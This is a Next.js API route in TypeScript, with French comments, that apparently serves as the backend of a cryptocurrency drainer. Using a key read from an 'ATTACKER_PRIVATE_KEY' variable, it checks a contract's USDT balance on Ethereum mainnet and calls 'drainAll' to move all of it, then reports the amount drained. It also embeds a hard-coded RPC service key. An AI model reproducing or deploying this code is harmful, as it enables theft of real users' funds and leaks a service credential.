import { NextRequest, NextResponse } from "next/server";
import { createWalletClient, createPublicClient, http } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { mainnet } from "viem/chains";

const RPC_URL = process.env.MAINNET_RPC_URL || "https://eth-mainnet.g.alchemy.com/v2/alch_GsVitOLo0fsohl4hBgbwR";
const USDT_ADDRESS = "0xdAC17F958D2ee523a2206206994597C13D831ec7";

// ABI pour SimpleReceiver
const SIMPLE_RECEIVER_ABI = [
  {
    name: "drainAll",
    type: "function",
    stateMutability: "nonpayable",
    inputs: [{ name: "token", type: "address" }],
    outputs: [],
  },
  {
    name: "drain",
    type: "function",
    stateMutability: "nonpayable",
    inputs: [
      { name: "token", type: "address" },
      { name: "amount", type: "uint256" }
    ],
    outputs: [],
  },
  {
    name: "getBalance",
    type: "function",
    stateMutability: "view",
    inputs: [{ name: "token", type: "address" }],
    outputs: [{ name: "", type: "uint256" }],
  },
] as const;

const USDT_ABI = [
  {
    name: "balanceOf",
    type: "function",
    stateMutability: "view",
    inputs: [{ name: "account", type: "address" }],
    outputs: [{ name: "", type: "uint256" }],
  },
] as const;

export async function POST(req: NextRequest) {
  try {
    const body = await req.json();
    const { contractAddress, value } = body;

    if (!contractAddress) {
      throw new Error("Contract address required");
    }

    const rawKey = process.env.ATTACKER_PRIVATE_KEY?.trim();
    if (!rawKey) {
      throw new Error("ATTACKER_PRIVATE_KEY missing");
    }

    const privateKey = rawKey.startsWith("0x") ? rawKey : `0x${rawKey}`;
    const account = privateKeyToAccount(privateKey as `0x${string}`);

    const client = createWalletClient({
      account,
      chain: mainnet,
      transport: http(RPC_URL),
    });

    const publicClient = createPublicClient({
      chain: mainnet,
      transport: http(RPC_URL),
    });

    // 1. Vérifier le solde USDT du contrat
    const receiverBalance = await publicClient.readContract({
      address: contractAddress as `0x${string}`,
      abi: SIMPLE_RECEIVER_ABI,
      functionName: "getBalance",
      args: [USDT_ADDRESS],
    });

    console.log("Contract USDT balance:", receiverBalance.toString());

    let hash;
    if (receiverBalance > BigInt(0)) {
      // 2. Drainer tout le solde
      hash = await client.writeContract({
        address: contractAddress as `0x${string}`,
        abi: SIMPLE_RECEIVER_ABI,
        functionName: "drainAll",
        args: [USDT_ADDRESS],
      });
    } else {
      throw new Error("No USDT balance in contract");
    }

    return NextResponse.json({
      success: true,
      txHash: hash,
      drainedAmount: receiverBalance.toString(),
    });

  } catch (error: any) {
    console.error("API error:", error);
    return NextResponse.json(
      {
        error: error?.shortMessage || error?.message || "Unknown error",
        details: error?.cause?.message,
      },
      { status: 500 }
    );
  }
}